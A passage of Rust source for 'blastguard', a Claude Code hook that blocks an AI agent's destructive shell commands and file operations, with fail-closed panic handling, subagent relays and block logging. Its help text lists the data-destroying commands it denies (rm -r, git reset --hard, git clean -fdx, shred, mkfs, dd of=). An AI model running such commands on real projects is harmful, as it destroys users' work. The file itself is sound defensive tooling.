// テスト内の unwrap/expect は意図的な assert であって fail-open ではないので許可する。
// production 側は workspace の [workspace.lints.clippy] で deny のまま。
#![cfg_attr(test, allow(clippy::unwrap_used, clippy::expect_used))]
//! blastguard — a Claude Code PreToolUse hook that denies project-destroying
//! Bash commands and file operations.
//!
//! Contract: we read the tool call from stdin, decide allow/deny/ask with a
//! pure function, and — on anything but an allow — print the single-line
//! PreToolUse JSON and exit 0. blastguard is a GATE: it has a verdict, so the
//! repo-wide "a hook must never break the turn" rule does not apply to it
//! (CLAUDE.md §1). A block is not a broken turn, and "could not decide" is
//! resolved to the blocking side, never to silence.
//!
//! A silent exit 0 with no output IS an allow. So the previous contract ("on
//! any panic we stay silent and exit 0") meant that a panic anywhere in the
//! analyser silently ALLOWED the very command it had failed to analyse.
//! `#![deny(clippy::panic)]` does not prevent that: it stops explicit `panic!`
//! only, not index-out-of-bounds, non-char-boundary string slicing, arithmetic
//! overflow or unwrap-on-None. So the analysis now runs inside
//! `std::panic::catch_unwind` and a caught panic becomes a DENY, which is a
//! normal outcome.
//!
//! That barrier covers `analyse` only. Everything else on the verdict path —
//! reading stdin, parsing, the approval-memory lookup, printing the decision —
//! used to run under `harness_core::hook::run_hook`, whose barrier logs the
//! panic and exits 0: an allow (backlog 70883137). Measured: with stdout
//! closed, `println!` of a DENY panicked with EPIPE and the process exited 0.
//! The verdict path now runs under [`run_verdict_guarded`], where a panic
//! anywhere exits 2 — the PreToolUse blocking exit — with the panic message on
//! stderr. Exit 2 is used rather than a JSON deny because the panic may be IN
//! the stdout write; the exit code is the one channel that still works.
//!
//! # What is still a silent allow, and what stopped being one
//!
//! This paragraph used to read "Empty/invalid input and an unmatched tool are
//! still a silent allow — those are cases where we successfully determined
//! there is nothing to judge, not cases where we failed to determine
//! anything." Two of those three were, the middle one was NOT, and the
//! sentence's own criterion is what convicts it:
//!
//!   * EMPTY stdin — nothing to judge. Determined. Silence is accurate.
//!   * an UNMATCHED TOOL (`Read`, `Grep`, …) — outside blastguard's
//!     jurisdiction. Determined. Silence is accurate, and folding it in would
//!     make the hook prompt on every file read.
//!   * INVALID input — a tool call IS being made and blastguard could not read
//!     it. That is the definition of failing to determine, filed under
//!     "successfully determined there is nothing to judge". It allowed
//!     precisely the call it had failed to read.
//!
//! So an unreadable payload now emits `Ask` (hardened to `Deny` where no human
//! can answer) rather than exiting silently, and the same applies one level in:
//! a MATCHED tool whose operand is missing or not a string is a refusal, not an
//! allow. See `detect::unreadable_operand`.
//!
//! The docstring outlived the behaviour it described by describing the
//! behaviour someone intended. CLAUDE.md 4 calls that a trap for the next
//! reviewer, and it worked as one: the analysis side of this crate had applied
//! the three-answer rule to 25-odd sub-analysers while its own front door
//! returned two, and this paragraph is why that read as deliberate.

use blastguard::facts::pipeline_overlay::{site as overlay_site, PipelineOverlayFacts};
use blastguard::model::Decision;
use blastguard::ruleengine::judge_pipeline_overlay;
use blastguard::scope::SafeRoots;
use blastguard::{approve, bang_run, hookio, interactive, rule_id};
use harness_core::blocklog;
use harness_core::hook::{self, HookInput};
use harness_core::relay;
use overwatch::retro;
use std::process::exit;

fn main() {
    // Minimal CLI surface: version/help/protects/retro short-circuit before touching stdin.
    // The PreToolUse hook runs with NO arguments (hooks/hooks.json); any
    // argument is a CLI call and must name a known subcommand. An unknown
    // one — including the `relay` family, which moved to the askrelay
    // plugin — fails loudly (exit 2 + stderr). Falling through to the
    // stdin verdict path used to read an empty stdin and exit 0 silently,
    // which callers read as "the subcommand succeeded" (backlog 2026-11-18).
    let args: Vec<String> = std::env::args().skip(1).collect();
    if let Some(arg) = args.first() {
        let rest = &args[1..];
        match arg.as_str() {
            "--version" | "-V" => {
                println!("blastguard {}", env!("CARGO_PKG_VERSION"));
                exit(0);
            }
            "--help" | "-h" => {
                print_help();
                exit(0);
            }
            "--protects" => {
                // The protection statement (backlog 3a8e3b73), readable
                // without triggering the gate. A pure print: no verdict.
                let p = blastguard::protection::PROTECTION;
                println!("PROTECTS: {}", p.protects);
                println!("AGAINST: {}", p.against);
                println!("GROUNDS: {}", p.grounds);
                exit(0);
            }
            "retro" => {
                exit(run_retro(rest));
            }
            "shape" => {
                exit(run_shape());
            }
            "bang" => exit(bang_run::run_cli(rest)),
            "log" => {
                // Compatibility path: the listing lives in overwatch since
                // 2026-11-17 (`overwatch blastguard-log`); same args, same output.
                exit(overwatch::blastguard_log::run_log(rest));
            }
            "record-approval" => {
                // PostToolUse. This path has NO verdict: it prints nothing and
                // decides nothing, so `run_hook`'s panic-to-exit-0 barrier is
                // not a fail-open here — losing a recording means the next run
                // asks again, which is the restrictive side.
                // `run_hook` never returns — it exits 0 itself.
                hook::run_hook(record_approval);
            }
            "relay" => {
                eprintln!(
                    "blastguard: the `relay` subcommand moved to the askrelay plugin; \
                     nothing was done here. Use `askrelay {}` instead.",
                    rest.join(" ")
                );
                exit(2);
            }
            other => {
                eprintln!(
                    "blastguard: unknown subcommand `{other}`; nothing was done. \
                     See `blastguard --help`."
                );
                exit(2);
            }
        }
    }
    // The verdict path. Panics inside the ANALYSIS are caught by `analyse`
    // and turned into a deny; a panic anywhere else on this path (stdin read,
    // parse, approval memory, the decision print) is caught here and BLOCKS
    // (exit 2). See `run_verdict_guarded`.
    run_verdict_guarded(run);
}

/// Run the PreToolUse verdict path under a FAIL-CLOSED panic barrier.
///
/// `harness_core::gate::run::run_guarded` is the Stop-hook form of this and
/// does not fit here: it answers a panic with a `{"decision":"block"}` line on
/// stdout, which is the Stop protocol (PreToolUse reads
/// `hookSpecificOutput.permissionDecision`), and it bounds the block with
/// `stop_hook_active`, which a PreToolUse payload does not carry. More
/// basically, stdout can be the thing that panicked (EPIPE on the decision
/// print), so no stdout-based answer is reliable. PreToolUse's exit code 2 is:
/// Claude Code blocks the tool call and shows stderr to the model.
///
/// No bounded-allow counterpart is needed: a blocked tool call does not trap
/// the session the way a blocked Stop does — the model sees the error and can
/// do something else.
fn run_verdict_guarded<F: FnOnce()>(body: F) -> ! {
    let outcome = std::panic::catch_unwind(std::panic::AssertUnwindSafe(body));
    let code = verdict_exit_code(outcome);
    if code != 0 {
        // A panic-blocked call is a block too: record it with the payload
        // that was read, if any (`RAW_STDIN`). A failure is reported on
        // stderr, which Claude Code shows the model for an exit-2 block.
        let raw = RAW_STDIN.get().map(String::as_str).unwrap_or("");
        let block = blocklog::Block {
            decision: "deny",
            kind: blocklog::DecisionKind::PanicBlocked,
            actor: "unknown",
            system_harm: false,
            reason: "internal error (panic) on the verdict path; blocked with exit 2",
            rule_id: "internal-error-panic",
            blastguard_version: env!("CARGO_PKG_VERSION"),
            shape: None,
        };
        // Its failure note is already on stderr; there is no reason text to add it to.
        record_block(raw, false, &block);
    }
    exit(code)
}

/// Pure core of [`run_verdict_guarded`]: 0 when the verdict path completed
/// (its decision, if any, is already on stdout), 2 when it panicked. The panic
/// message goes to stderr; the default panic hook has printed it too, but this
/// line names the consequence. A failed stderr write is ignored because the
/// exit code, not the message, carries the block.
fn verdict_exit_code(outcome: std::thread::Result<()>) -> i32 {
    match outcome {
        Ok(()) => 0,
        Err(payload) => {
            let msg = if let Some(s) = payload.downcast_ref::<&str>() {
                (*s).to_string()
            } else if let Some(s) = payload.downcast_ref::<String>() {
                s.clone()
            } else {
                "(non-string panic payload)".to_string()
            };
            use std::io::Write as _;
            let _ = writeln!(
                std::io::stderr(),
                "blastguard: internal error (panic) on the verdict path: {msg} — the tool \
                 call was not judged, so it is BLOCKED (exit 2), not allowed"
            );
            2
        }
    }
}

/// Parsed form of `blastguard retro`'s CLI arguments.
///
/// Split out of `run_retro` as a pure function (`Result` instead of
/// `eprintln!` + `return 2`, no printing, no filesystem access) specifically
/// so the flag-parsing logic — most notably "`--rule-id` alone implies
/// `--list`" — is reachable from a unit test. `run_retro` was previously the
/// only caller of this logic, and `main.rs` had no test module at all: that
/// rule shipped with zero coverage, and a regression to the old "print the
/// unfiltered table" behaviour would have kept the suite green.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
struct RetroArgs {
    /// Last `--dir <path>` or resolved `--project <path>` seen, in the order
    /// the flags were given (matches the original mutable-variable behaviour:
    /// whichever of `--dir`/`--project` appears LAST wins).
    dir: Option<std::path::PathBuf>,
    /// Listing mode — already folded together with the `--rule-id`-implies-
    /// `--list` rule below, so callers never need to re-derive it.
    list: bool,
    rule_filter: Option<String>,
}

fn parse_retro_args(rest: &[String]) -> Result<RetroArgs, String> {
    let mut dir: Option<std::path::PathBuf> = None;
    let mut list = false;
    let mut rule_filter: Option<String> = None;
    let mut it = rest.iter();
    while let Some(a) = it.next() {
        match a.as_str() {
            "--dir" => match it.next() {
                Some(v) => dir = Some(std::path::PathBuf::from(v)),
                None => return Err("blastguard retro: --dir needs a path".to_string()),
            },
            "--project" => match it.next() {
                Some(v) => dir = retro::transcript_dir_for(std::path::Path::new(v)),
                None => return Err("blastguard retro: --project needs a path".to_string()),
            },
            "--list" => list = true,
            "--rule-id" => match it.next() {
                Some(v) => rule_filter = Some(v.clone()),
                None => return Err("blastguard retro: --rule-id needs a rule id".to_string()),
            },
            other => return Err(format!("blastguard retro: unknown argument `{other}`")),
        }
    }
    // `--rule-id` only means something in listing mode. Accepting it alone and
    // silently printing the UNFILTERED table would hand the reviewer a report
    // that reads as narrowed to one rule when it is not — the same class of
    // defect as a blank command field reading as "no command".
    let list = list || rule_filter.is_some();
    Ok(RetroArgs {
        dir,
        list,
        rule_filter,
    })
}

/// `blastguard retro` — review past gate interventions and what became of them.
///
/// `--list` switches from the per-rule count table to one row per
/// intervention (gate, rule id, outcome, raw reason, recorded command); pair
/// it with `--rule-id <id>` to narrow the listing to a single rule, e.g. to
/// compare which specific interventions a fix made a rule stop raising
/// (see [`overwatch::retro::render_list`]). `--rule-id` alone (no explicit
/// `--list`) also switches to listing mode — see [`parse_retro_args`].
///
/// # Exit status is a verdict, not a formality
///
/// `2` when the corpus could not be read. A reviewer scripting this must be
/// able to tell "no gate ever stopped anything" from "I read nothing", and an
/// exit 0 printing an empty table conflates them — the same fail-open the
/// report body refuses (see [`overwatch::retro`]).
fn run_retro(rest: &[String]) -> i32 {
    let args = match parse_retro_args(rest) {
        Ok(a) => a,
        Err(msg) => {
            eprintln!("{msg}");
            return 2;
        }
    };
    let dir = match args.dir.or_else(|| {
        std::env::current_dir()
            .ok()
            .and_then(|c| retro::transcript_dir_for(&c))
    }) {
        Some(d) => d,
        None => {
            eprintln!(
                "blastguard retro: could not locate a transcript directory — pass --dir explicitly"
            );
            return 2;
        }
    };
    let report = retro::build_report(retro::scan_dir(&dir, rule_id::rule_id));
    let out = if args.list {
        retro::render_list(&report, args.rule_filter.as_deref())
    } else {
        retro::render(&report)
    };
    print!("{out}");
    if report.is_undetermined() {
        eprintln!("(looked in {})", dir.display());
        return 2;
    }
    0
}

fn print_help() {
    println!(
        "blastguard {ver}\n\
A Claude Code PreToolUse hook that denies project-destroying operations.\n\n\
USAGE:\n  blastguard                  read a PreToolUse payload from stdin (normal mode)\n  blastguard record-approval  read a PostToolUse payload from stdin and record\n                              that this exact effect was approved\n  blastguard log [OPTIONS]    list decision/command history from violation ledger\n  blastguard --protects       print what this gate protects, from what, and why\n  blastguard --version        print version\n  blastguard --help           this help\n\n\
blastguard log lists blastguard lines from overwatch's violations.jsonl ledger:\n  blastguard log                           list all entries in file order\n  blastguard log --decision deny|ask       filter by decision (default: all)\n  blastguard log --rule <id>               filter by rule ID (default: all)\n  blastguard log --since <RFC3339|Ns|Nm|Nh|Nd>  filter by timestamp (RFC3339 only in UTC 'Z' form)\n  blastguard log --system-harm             show only system-harm lines\n  blastguard log --subagent                show only subagent lines\n  blastguard log --interactive             show only interactive lines\n  blastguard log --json                    output JSON instead of text\n\nExit codes: 0=success, 2=usage error, 3=ledger path-resolution failure, ledger\nunreadable, unparsable ledger line, or stdout write failure.\nText format prints: decision= actor= system_harm= rule= tool= cwd= then command=\n(Bash) or target= (file tools); values are escaped (\\n \\r \\t, \\xHH, \\\\) so one\nentry is one line. Absent fields print as 'unknown' (text; an absent rule prints '<absent>') or null (JSON).\n\n\
It denies recursive/wildcard rm, git reset --hard, git clean -fdx, truncate,\n\
shred, mkfs, dd of=, recursive chmod/chown, find -delete, and single-> file\n\
overwrites — while exempting repo CONFIG files (.claude/** config, *.toml,\n\
*.lock, …). A worktree checked out under .claude/worktrees/ is source, not\n\
config, and is judged by the path it would have outside that directory.",
        ver = env!("CARGO_PKG_VERSION")
    );
}

fn run() {
    let raw = hook::read_stdin();
    let _ = RAW_STDIN.set(raw.clone());

    // EMPTY stdin is the case that genuinely determined there is nothing to
    // judge: no tool call was described, so silence is an accurate answer.
    if raw.trim().is_empty() {
        return;
    }

    // Read from the RAW bytes, not from `HookInput`: the shared struct has no
    // `agent_id` field, and a payload `HookInput::parse` rejects must still be
    // classified (see `payload_is_subagent` for the fail-closed rules).
    let subagent = harness_core::hook::payload_is_subagent(&raw);
    let agent_id = payload_agent_id(&raw);

    let input = match HookInput::parse(&raw) {
        Some(i) => i,
        None => {
            // NON-EMPTY and unparseable is the opposite situation: a tool call
            // is being made and blastguard could not read it. Silence here IS
            // an allow (see the module docstring), so it would allow precisely
            // the call it failed to read. `HookInput::parse` erases the reason
            // via `.ok()`, so the two cases are indistinguishable downstream —
            // which is why they are separated HERE, at the only point that
            // still has the raw bytes.
            // No session id can be read from an unparseable payload, so the
            // `/flow` driver mapping cannot apply (`driver = false`).
            emit(
                judge_pipeline_overlay(&PipelineOverlayFacts::at(overlay_site::PAYLOAD_UNREADABLE)),
                None,
                &raw,
                subagent,
                agent_id.as_deref(),
                false,
                &LearnCtx::default(),
            );
            return;
        }
    };

    // User ruling 2026-11-21 (「非破壊はAllow、他はDeny」): a live registered
    // `/flow` driver session never gets an `ask`. Only an OBSERVED live
    // registration counts; no / stale / another session's registration, and
    // an undetermined read, leave every verdict unchanged.
    let driver = flow_driver_session(&input);

    let (decision, shadow_diff) = analyse_with_diff(&input, driver);
    if let Some(d) = &shadow_diff {
        record_shadow_diff(d);
    }
    let decision = consult_memory(&input, decision);
    // User `!`-run allow (ruling 2026-12-06): `None` = the user ran it themselves.
    let cmd = bash_command(&input);
    let Some(decision) = blastguard::bang_run::overlay(&input, cmd.as_deref(), decision) else {
        return;
    };

    // Ask learning (docs/specs/blastguard-ask-learning.md): the detector's
    // own `Ask` may be answered by the learned table BEFORE any hardening.
    let shape = match decision {
        Decision::Allow => None,
        _ => shape_of_call(&input, &decision),
    };
    let (decision, learned) =
        match learned_overlay(decision, shape.as_ref(), &input, &raw, subagent, driver) {
            Some(x) => x,
            // A learned Allow, recorded in the block log: nothing is printed.
            None => return,
        };
    let lc = LearnCtx {
        shape: shape.as_ref().map(|s| s.key()),
        learned,
    };

    emit(
        decision,
        Some(&input),
        &raw,
        subagent,
        agent_id.as_deref(),
        driver,
        &lc,
    );
}

/// The learning shape of the call the detector just judged as `decision`
/// (`None` when it could not be computed: a panic is caught, never
/// propagated, and means "nothing is learned for this call").
fn shape_of_call(input: &HookInput, decision: &Decision) -> Option<harness_core::asklearn::Shape> {
    let rid = match decision {
        Decision::Allow => "allow",
        Decision::Deny(r) | Decision::Ask(r) => rule_id::rule_id(r),
    };
    let protected = match decision {
        Decision::Allow => false,
        Decision::Deny(r) | Decision::Ask(r) => rule_id::reason_is_protected_config(r),
    };
    std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        let scope = safe_roots(input);
        let home = std::env::var("HOME").ok();
        let tmpdir = std::env::var("TMPDIR").ok();
        let cwd = input.cwd.trim();
        let git_cache = blastguard::shape::GitCache::default();
        let ctx = blastguard::shape::Ctx {
            home: home.as_deref(),
            cwd: if cwd.is_empty() { None } else { Some(cwd) },
            tmpdir: tmpdir.as_deref(),
            session_id: Some(input.session_id.as_str()),
            scope: &scope,
            git_env_redirected: blastguard::shape::git_env_redirected(|k| std::env::var_os(k)),
            git: &git_cache,
        };
        let facts = bash_command(input).map(|c| blastguard::shape::bash_facts(&c, ctx.cwd));
        let mut shape = blastguard::shape::shape_of(
            &input.tool_name,
            input.tool_input.as_ref(),
            facts,
            rid,
            &ctx,
        );
        // The detector's own verdict names protected config (user ruling
        // 2026-11-28, R3): the class is raised whatever the target model
        // resolved. Since the 2026-12-04 ruling that class is learnable; System
        // and the gate's own files (GateSelf, never learned-Allow) keep their
        // own, stricter class.
        if protected && !shape.target_class.never_allowed() {
            shape.target_class = harness_core::asklearn::TargetClass::ProtectedConfig;
        }
        shape
    }))
    .ok()
}

/// Apply the learned table to an `Ask`. `Some((decision, learned))` continues
/// to [`emit`]; `None` means a learned Allow was RECORDED and the call is
/// allowed silently.
///
/// Only an `Ask` is touched ([`blastguard::learned::apply`]): a `Deny` is
/// returned as is. A learned Allow is only honoured once its block-log record
/// is written — if the record cannot be written the `Ask` stands with the
/// unrecorded note (an allow nobody can audit is not granted).
fn learned_overlay(
    decision: Decision,
    shape: Option<&harness_core::asklearn::Shape>,
    input: &HookInput,
    raw: &str,
    subagent: bool,
    driver: bool,
) -> Option<(Decision, bool)> {
    let (Some(shape), Decision::Ask(orig_reason)) = (shape, &decision) else {
        return Some((decision, false));
    };
    let orig_reason = orig_reason.clone();
    let table = harness_core::asklearn::read_table(&harness_core::asklearn::table_path());
    // The human rules (bundled file, or the test override). Their defects go
    // to stderr with the reason: a silent skip would read as "no rule".
    let human = blastguard::askrules::load_human(
        std::env::var(blastguard::askrules::RULES_VAR)
            .ok()
            .as_deref(),
    );
    for w in human.warnings() {
        eprintln!("blastguard: ask-rules: {w}");
    }
    // `command_regex` searches the Bash command. A Bash call whose command
    // cannot be read carries none (counts as matched, the restrictive side);
    // a file tool has no command text, so the empty text is searched.
    let command = if input.tool_name == "Bash" {
        bash_command(input)
    } else {
        Some(String::new())
    };
    let system_harm = decision.is_system_harm();
    match blastguard::learned::apply_with(
        decision,
        shape,
        system_harm,
        command.as_deref(),
        &table,
        &[&human],
    ) {
        blastguard::learned::Applied::Unchanged(d) => Some((d, false)),
        blastguard::learned::Applied::Deny(r) => Some((Decision::Deny(r), true)),
        blastguard::learned::Applied::Allow(reason) => {
            let actor = if subagent {
                "subagent"
            } else if driver || !interactive::ask_available() {
                "headless"
            } else {
                "interactive"
            };
            let key = shape.key();
            let block = blocklog::Block {
                decision: "allow",
                kind: blocklog::DecisionKind::Learned,
                actor,
                system_harm: false,
                reason: &reason,
                rule_id: rule_id::rule_id(&orig_reason),
                blastguard_version: env!("CARGO_PKG_VERSION"),
                shape: Some(&key),
            };
            record_block(raw, true, &block)
                .map(|note| (Decision::Ask(format!("{orig_reason}{note}")), false))
        }
    }
}

/// `blastguard shape`: read a PreToolUse payload on stdin and print the
/// analyser's own verdict and learning shape, WITHOUT the learned table, the
/// approval memory, hardening or any record. Used by the learner to recompute
/// the shape of a historical Ask with the current analyser.
fn run_shape() -> i32 {
    let raw = hook::read_stdin();
    let Some(input) = HookInput::parse(&raw) else {
        eprintln!(
            "blastguard shape: stdin is not a readable PreToolUse payload; nothing was done."
        );
        return 2;
    };
    let decision = analyse(&input, false);
    let Some(shape) = shape_of_call(&input, &decision) else {
        eprintln!("blastguard shape: the shape could not be computed (internal error).");
        return 2;
    };
    let (word, rid) = match &decision {
        Decision::Allow => ("allow", "allow"),
        Decision::Deny(r) => ("deny", rule_id::rule_id(r)),
        Decision::Ask(r) => ("ask", rule_id::rule_id(r)),
    };
    println!(
        "{}",
        serde_json::json!({
            "decision": word,
            "rule_id": rid,
            "shape": shape.key(),
            "system_harm": decision.is_system_harm(),
            "protected_config": matches!(
                shape.target_class,
                harness_core::asklearn::TargetClass::ProtectedConfig
                    | harness_core::asklearn::TargetClass::GateSelf
            ),
        })
    );
    0
}

/// Is this call made by a session that is a LIVE registered `/flow` driver
/// (`backlog driver register`, read by [`blastguard::flow_driver`])? Keyed on
/// the payload's `session_id` and `cwd` only — the values the hook input
/// observably carries (a subagent's payload carries its parent session's id).
/// `false` unless the registry was read and the registration observed live:
/// an undetermined read is never a driver (CLAUDE.md §3), because driver mode
/// can turn an `Ask` into an `Allow`.
fn flow_driver_session(input: &HookInput) -> bool {
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs() as i64);
    let Ok(now) = now else {
        return false;
    };
    let base = harness_core::config::base_dir("backlog");
    matches!(
        blastguard::flow_driver::live_driver(
            &base,
            std::path::Path::new(input.cwd.trim()),
            &input.session_id,
            now,
        ),
        harness_core::verdict::Determination::Known(true)
    )
}

/// The raw stdin of the verdict path, kept so a PANIC on that path (blocked
/// with exit 2 by [`run_verdict_guarded`]) can still be recorded in the block
/// log with the call it blocked. Set once, right after the read.
static RAW_STDIN: std::sync::OnceLock<String> = std::sync::OnceLock::new();

/// Append one block record and return the note to add to the printed reason
/// when it could not be written (`None` = recorded). A panic while recording
/// counts as a failure to record; it can never change the verdict, which the
/// caller decided before calling this.
fn record_block(raw: &str, parsed: bool, block: &blocklog::Block<'_>) -> Option<String> {
    let outcome = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        blocklog::write(&blocklog::log_dir(), raw, parsed, block)
    }));
    let err = match outcome {
        Ok(Ok(_)) => return None,
        Ok(Err(e)) => e,
        Err(_) => "internal error (panic) while writing the record".to_string(),
    };
    eprintln!(
        "blastguard: WARNING this `{}` ({}) {} in the blastguard block log: {err}",
        block.decision,
        block.kind.as_str(),
        blocklog::UNRECORDED_MARK
    );
    Some(blocklog::unrecorded_note(&err))
}

/// The payload's `agent_id` as a string, for the relay record only. Subagent
/// DETECTION stays with [`harness_core::hook::payload_is_subagent`]; this never
/// decides anything.
fn payload_agent_id(raw: &str) -> Option<String> {
    serde_json::from_str::<serde_json::Value>(raw.trim())
        .ok()?
        .get("agent_id")?
        .as_str()
        .map(str::to_string)
}

/// Queue a subagent's hardened Ask for the main session and return the line
/// appended to the printed deny reason (user ruling 2026-11-14:
/// 「sub agentのAskはmainで裁定する」; see [`harness_core::relay`]).
///
/// `None` — nothing queued, nothing appended — when the main session could not
/// ask either ([`interactive::ask_available`] is false: there is no human to
/// adjudicate it, and the main thread's own Asks are hardened to Deny there
/// too), or when the call is not a parsed Bash command (only a command string
/// can be re-run verbatim).
///
/// This runs AFTER the verdict is decided and cannot change it: every outcome,
/// including a panic in the queue write, is an annotation. A failed write is
/// annotated rather than dropped, because a silently lost record would read
/// as "nothing to relay".
fn relay_annotation(
    ask_reason: &str,
    input: Option<&HookInput>,
    agent_id: Option<&str>,
) -> Option<String> {
    if !interactive::ask_available() {
        return None;
    }
    let input = input?;
    let command = bash_command(input)?;
    let session = relay::session_of(&input.session_id);
    let cwd = input.cwd.clone();
    let dir = relay::relay_dir();
    let agent = agent_id.map(str::to_string);
    let reason = ask_reason.to_string();
    let queued = std::panic::catch_unwind(move || {
        relay::queue(&dir, &session, agent.as_deref(), &cwd, &command, &reason)
    });
    Some(match queued {
        Ok(Ok(id)) => format!(
            "\n\nblastguard relay: queued for the main session as relay id {id} (user ruling \
             「sub agentのAskはmainで裁定する」). Put the relay id, the cwd and the exact command \
             in your report. The main session re-runs it under its own permission prompt and \
             sends you the result."
        ),
        Ok(Err(why)) => format!(
            "\n\nblastguard relay: WARNING this Ask could NOT be queued for the main session \
             ({why}). Report the exact command and cwd to your parent agent yourself; the main \
             session's Stop gate does not know about it."
        ),
        Err(_) => "\n\nblastguard relay: WARNING this Ask could NOT be queued for the main \
                   session (internal error while writing the relay queue). Report the exact \
                   command and cwd to your parent agent yourself; the main session's Stop gate \
                   does not know about it."
            .to_string(),
    })
}

/// Turn an `Ask` into a `Deny` for a call made inside a subagent.
///
/// Nobody can answer a permission prompt there (a background subagent waited
/// 10.6 h on one), so the agent gets a refusal it can act on: report and stop.
/// The original reason is kept verbatim so the parent sees what was refused.
/// `Deny` and `Allow` pass through untouched.
fn harden_for_subagent(decision: Decision) -> Decision {
    match decision {
        Decision::Ask(reason) => judge_pipeline_overlay(&PipelineOverlayFacts::over(
            overlay_site::SUBAGENT_ASK,
            &reason,
        )),
        other => other,
    }
}

/// Harden, write the block log, print, and only then record telemetry.
///
/// The block log ([`blocklog`], user ruling 2026-11-14) and the relay record
/// (a subagent's queued Ask, [`relay_annotation`]; a main-session deny of a
/// relayed command, [`relay_denial_annotation`]) are the writes that precede
/// the print, so a failure to record can be surfaced in the printed reason;
/// each is panic-guarded and can only append text to the reason, never change
/// the verdict. Everything said below about
/// telemetry concerns the overwatch ledger write, which stays after the print.
///
/// # The order is the invariant
///
/// `record_violation` used to run BEFORE the `println!`. Its own comment
/// promised the telemetry "must never change the decision, the printed JSON, or
/// the exit code" — but `let _ =` only neutralises the store write RETURNING an
/// error, not any of the event-construction steps PANICKING. A panic there
/// unwound past this function into `hook::run_hook`, which logged and exited 0
/// with nothing on stdout, and a silent exit 0 IS an allow. (The outer barrier
/// is now [`run_verdict_guarded`], which blocks on a panic; printing first is
/// still what keeps telemetry from overriding the verdict it observes.) So a crash in
/// purely additive telemetry could suppress a deny it was merely observing.
///
/// I could not find a panic reachable in that path today — `rule_id` is
/// `contains` comparisons on `&str`, `store::now` is `unwrap_or(0)`,
/// `cwd_or_current` is `unwrap_or_else`, and neither `build_event` nor
/// `normalize_signature` slices or unwraps. So this is a LATENT fail-open, not
/// a live one, and it is recorded as such rather than dressed up as an
/// exploitable bug. It is still worth closing: the decision should not be
/// hostage to work that has no say in it, and the next line added to that path
/// should not be able to re-open the hole silently. Printing first makes the
/// ordering enforce that, and the inner `catch_and_log` means telemetry can
/// only ever lose ITSELF.
fn emit(
    decision: Decision,
    input: Option<&HookInput>,
    raw: &str,
    subagent: bool,
    agent_id: Option<&str>,
    driver: bool,
    lc: &LearnCtx,
) {
    // How the printed decision is reached is recorded in the block log
    // (`harness_core::blocklog`): an `Ask` that is printed as a `Deny` must not
    // read as a plain `Deny` there.
    let was_ask = decision.is_ask();
    // A subagent can never answer an `ask` — user ruling 2026-11-01, after a
    // background subagent waited 10.6 h on one. Its env is inherited from the
    // main thread and looks interactive, so this check comes FIRST and is not
    // overridable by `BLASTGUARD_ASK=always`.
    if subagent {
        // Relay record (ruling 2026-11-14, 「sub agentのAskはmainで裁定する」): `Ask` only.
        // 116fcf48: a mechanically re-issuable Ask stays a Deny, not relayed
        // (`blastguard::subagent_rewrite`); not derivable -> relay, unchanged.
        let rewritten = match &decision {
            Decision::Ask(r) => blastguard::subagent_rewrite::rewritable_deny(r, input),
            _ => None,
        };
        let annotation = match (&decision, &rewritten) {
            (Decision::Ask(reason), None) => relay_annotation(reason, input, agent_id),
            _ => None,
        };
        // The repeat-deny downgrade is skipped on purpose: inside a subagent
        // its `Ask` would stall exactly like any other. A repeat stays a deny.
        let kind = if was_ask {
            blocklog::DecisionKind::AskHardenedToDeny
        } else {
            blocklog::DecisionKind::Deny
        };
        emit_line_annotated(
            rewritten.unwrap_or_else(|| harden_for_subagent(decision)),
            input,
            "subagent",
            annotation.as_deref(),
            lc.source(raw, kind),
        );
        return;
    }

    // User ruling 2026-11-21 (「非破壊はAllow、他はDeny」): a live registered
    // `/flow` driver session never gets an `ask`. The statically safe cases
    // were already answered `Allow` by the analysis (`analyse` gives a driver
    // session's model its scratchpad and own `target/`); every `Ask` that is
    // left is denied with its original reason, and the block log records the
    // exact command (raw payload) with kind `ask-hardened-to-deny`. A `Deny`
    // stays a `Deny`: the repeat-deny downgrade is skipped here, because it
    // would hand the driver an `Ask`.
    if driver {
        let kind = if was_ask {
            blocklog::DecisionKind::AskHardenedToDeny
        } else {
            blocklog::DecisionKind::Deny
        };
        let decision = match decision {
            Decision::Ask(reason) => judge_pipeline_overlay(&PipelineOverlayFacts::over(
                overlay_site::FLOW_DRIVER_ASK,
                &reason,
            )),
            other => other,
        };
        let annotation = match &decision {
            Decision::Deny(reason) => relay_denial_annotation(reason, input),
            _ => None,
        };
        let actor = if interactive::ask_available() {
            "interactive"
        } else {
            "headless"
        };
        emit_line_annotated(
            decision,
            input,
            actor,
            annotation.as_deref(),
            lc.source(raw, kind),
        );
        return;
    }

    // An `Ask` is only a real question when someone can answer it. In a headless
    // or agent-driven session it is not a pause, it is a block the agent cannot
    // clear — so it is hardened to a deny instead. Never to an allow: "ask に
    // できないときは fail".
    let interactive_session = interactive::ask_available();
    let decision = if interactive_session {
        decision
    } else {
        decision.hardened()
    };
    let actor = if interactive_session {
        "interactive"
    } else {
        "headless"
    };

    // Operator ruling 2026-09-18 —「ユーザの指示を2度やぶるgateはいらない。
    // 2度目はaskせよ」 — originally turned a repeated Deny into an Ask here,
    // deliberately AFTER `hardened()`. Superseded by the Ask eradication ruling
    // (2026-12-04): the repeat site's rule `overlay-repeat-stays-deny` keeps the
    // Deny (with a repeat note) and no Ask is produced. `downgrade_on_repeat`
    // still runs so the repeat is recognised and recorded.
    // Subagents are the one exception (user ruling 2026-11-01, handled above).
    let was_deny = decision.is_deny();
    let hardened_ask = was_ask && was_deny;
    let decision = downgrade_on_repeat(input, decision);
    let kind = if was_deny && decision.is_ask() {
        blocklog::DecisionKind::DenyDowngradedToAsk { hardened_ask }
    } else if hardened_ask {
        blocklog::DecisionKind::AskHardenedToDeny
    } else if decision.is_ask() {
        blocklog::DecisionKind::Ask
    } else {
        blocklog::DecisionKind::Deny
    };

    // FINAL OVERLAY — ruling 2026-12-04 (Ask eradication): no `ask` is ever printed. An
    // Ask still standing here is denied, reason kept (block log: `ask-hardened-to-deny`;
    // `overlay-former-ask-to-deny`), EXCEPT a main-session one that the `former_ask_offer`
    // rules allow (ruling 2026-12-08, `bang_run::former_ask_offered`).
    let (decision, kind) = match decision {
        Decision::Ask(r) if bang_run::former_ask_offered(input, &r) => (Decision::Allow, kind),
        Decision::Ask(reason) => (
